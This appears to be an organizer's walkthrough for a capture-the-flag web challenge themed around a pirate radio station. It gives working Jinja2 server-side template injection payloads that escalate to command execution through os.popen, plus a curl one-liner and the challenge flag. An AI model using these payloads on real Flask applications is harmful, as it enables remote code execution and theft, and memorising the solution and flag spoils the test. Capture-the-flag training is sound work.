# VICE SIGNAL 99.6 — DEAD AIR
## Full A-to-Z Walkthrough (Organizer / Writer-up Reference)

> ⚠️ **Organizer-only.** This file is the complete solve, including the
> working exploit and the flag. Never hand this folder to players — only
> `challenge/` (and, if you want, `challenge/description.md` /
> `challenge/hints.md`) should ever reach them.

---

### The scene

It's 2026. Somewhere in the sprawl of Leonida, an unlicensed transmitter on
**99.6 MHz** has been keeping half of Vice City up at night for months.
Nobody's ever seen the DJ. Nobody knows where the antenna actually is.
Everybody calls them **Ghostwave**.

Tonight the feed cuts out mid-sentence. The website's still up, the
schedule still ticks over, the DJ message wall is still taking submissions
— but the actual broadcast is gone. Dead air.

You've been brought in to find out what happened to the signal, and to pull
whatever's left of the last transmission back out of the wreckage.

---

## A — First contact: reading the room

Load `http://localhost:5000/`. The on-air badge says **DEAD AIR**, and the
radio screen just loops "Signal unavailable. Retrying...". That's
atmosphere, not a bug — don't waste time trying to "fix" the player.

The real work starts in the nav bar. A real investigator doesn't just stare
at the homepage; they walk every page of the site first:

- `/schedule` — a normal broadcast schedule. One row stands out: a
  **00:30 "Dead Air Block"** with `DJ: UNKNOWN`, flagged in the table as
  scheduled but never aired.
- `/dj-messages` — a public guestbook. Normal form, normal behavior, no
  obvious bug here. (It's a deliberate decoy — a plausible-looking
  user-input feature that is *not* the vulnerable one.)
- `/transmission/preview` — described as an "internal engineering tool"
  for previewing how a ticker caption will look before it airs.
- `/diagnostics` — a raw engineering log.

Two pages (`preview`, `diagnostics`) clearly don't belong on a public
marketing site for a radio station. That's the signal, so to speak, that
the investigation narrows down to.

---

## B — Reading the diagnostics log like an incident report

`/diagnostics` is written as a terse ops log, exactly like something an
engineer would leave behind after a bad night:

```
[22:59:58] transmitter heartbeat OK
[23:00:01] scheduler: queued block "Dead Air Block" (TX-0996-GHOSTWAVE)
[23:00:02] caption-engine: rendering caption via /transmission/preview
[23:00:02] caption-engine: template render completed in 4ms
[23:00:03] transmitter: signal lost mid-broadcast
[23:00:03] scheduler: fallback to static loop
[23:00:04] note (engineer): preview tool renders raw caption text server-side,
           same engine used by the live ticker. remember -- unescaped tags
           pass straight into the template. do NOT paste untrusted captions
           into prod until this is patched.
[23:00:09] archive: transmission TX-0996-GHOSTWAVE written to disk, awaiting recovery
```

Three facts fall out of this, and all three matter:

1. The outage is tied to the **caption engine behind `/transmission/preview`**.
2. That engine **renders raw caption text server-side through a template**,
   and an engineer already flagged that unescaped tags flow straight into
   it — a plain-language description of a template-injection bug, without
   ever saying "Jinja2" or "SSTI" out loud.
3. The missing transmission (`TX-0996-GHOSTWAVE`) was **archived to disk**,
   not served over the network. So the goal isn't "find a hidden HTTP
   endpoint" — it's "get the engine to read a file for you."

This is the whole investigation in miniature: observe behavior, read the
log like evidence, and let it point you at a feature rather than guessing
blindly at exploits.

---

## C — Confirming the caption engine actually evaluates input

Open `/transmission/preview`. The UI says it "supports basic text styling
only" and that unrecognized tags are rejected. Don't trust a feature's own
marketing copy — test it.

Submit the most boring, classic SSTI probe there is:

```
{{ 7*7 }}
```

The rendered ticker preview shows **`49`**, not the literal text
`{{ 7*7 }}`. That one request proves the caption isn't being HTML-escaped
and displayed — it's being evaluated as a template expression on the
server, using Jinja2 (confirmed by the stack: Flask + Jinja2 +
`render_template_string`). This is Server-Side Template Injection.

At this point you have *expression evaluation*, not yet *file access* or
*command execution*. The next section is about escalating.

---

## D — Escalating: from "evaluate an expression" to "run a command"

The textbook Jinja2 SSTI escalation walks the Python object graph from any
string literal, through `__class__` / `__mro__` / `__subclasses__()`, to
find a class that gives you code execution — classically
`subprocess.Popen`.

Try enumerating what's loaded:

```jinja2
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

This returns a (long) list of classes currently loaded in the Python
process. If you specifically go hunting for `Popen` here, you won't find
it — **this application never imports `subprocess`**, so that class simply
isn't loaded into memory, and the textbook payload (the one copy-pasted
from most SSTI cheat sheets) fails silently. This is the deliberate "medium"
step: a player who only knows the canned payload gets stuck here and has to
actually reason about *why* it isn't working.

The fix is to stop looking for a specific class name and instead search by
*capability*. Any class whose `__init__` lives in a module that itself
imported `os` will have an `os` reference sitting in
`__init__.__globals__`. Walk the subclass list and filter on that instead of
guessing names:

```jinja2
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if 'os' in c.__init__.__globals__ %}{{ c.__module__ }}.{{ c.__name__ }}|{% endif %}
{% endfor %}
```

Submitted as the caption, this prints a pipe-separated list of
module-qualified class names — dozens of them, pulled from Flask, Jinja2,
`logging`, `zipfile`, `click`, etc. (anything already imported by the
running app or its dependencies). One of the simplest, most reliable picks
on a stock Flask+Jinja2 app is **`jinja2.utils.Cycler`** — it's guaranteed
to be loaded because the application is, itself, using Jinja2.

---

## E — Dead Air: recovering the transmission

With a usable class in hand, pull the `os` module straight out of its
`__init__.__globals__` dict and call `os.popen()` on it directly — no
`subprocess.Popen` required at all:

```jinja2
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == 'Cycler' %}
    {{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}
  {% endif %}
{% endfor %}
```

Submit that whole block as the `caption` field of a `POST
/transmission/preview`. The "ON-AIR TICKER PREVIEW" box renders the
contents of `challenge/flag.txt` — the archived transmission the
diagnostics log mentioned, finally recovered:

```
ARC{dead_air_vice_signal_996_<random-hex>}
```

(The exact suffix is a random token generated per-deployment with
`secrets.token_hex` — it is not guessable from the story, and only ever
appears by actually running this exploit against a live instance.)

### Reproducing it with curl

```bash
curl -s -X POST http://localhost:5000/transmission/preview \
  --data-urlencode "caption={% for c in ''.__class__.__mro__[1].__subclasses__() %}{% if c.__name__ == 'Cycler' %}{{ c.__init__.__globals__['os'].popen('cat challenge/flag.txt').read() }}{% endif %}{% endfor %}"
```

Grep the response body for `ARC{` to pull the flag out of the HTML.

### Reproducing it with the reference solver

```bash
python walkthrough/solve.py http://localhost:5000
```

---

## Why this is "medium" and not "easy"

- The vulnerable feature isn't on the homepage path — it has to be found by
  actually reading every page, including a decoy input form
  (`/dj-messages`) that looks just as promising but isn't exploitable.
- The diagnostics log gives a *behavioral* clue ("renders raw caption text
  server-side... unescaped tags pass straight into the template"), not a
  named vulnerability class. The player has to translate that into "try
  SSTI" themselves.
- The textbook `Popen`-subclass payload — the first thing anyone pastes
  from an SSTI cheat sheet — **does not work** here, because `subprocess`
  is never imported by the app. Solving it requires understanding *why*
  the canned payload failed and pivoting to a globals-search technique
  instead of just trying more random class names.
- The flag is never present in any HTTP response, static file, or page
  source until the exploit actually runs — there is no shortcut past the
  SSTI.

## Flag

```
ARC{dead_air_vice_signal_996_52bb5c9b44ebd859}
```
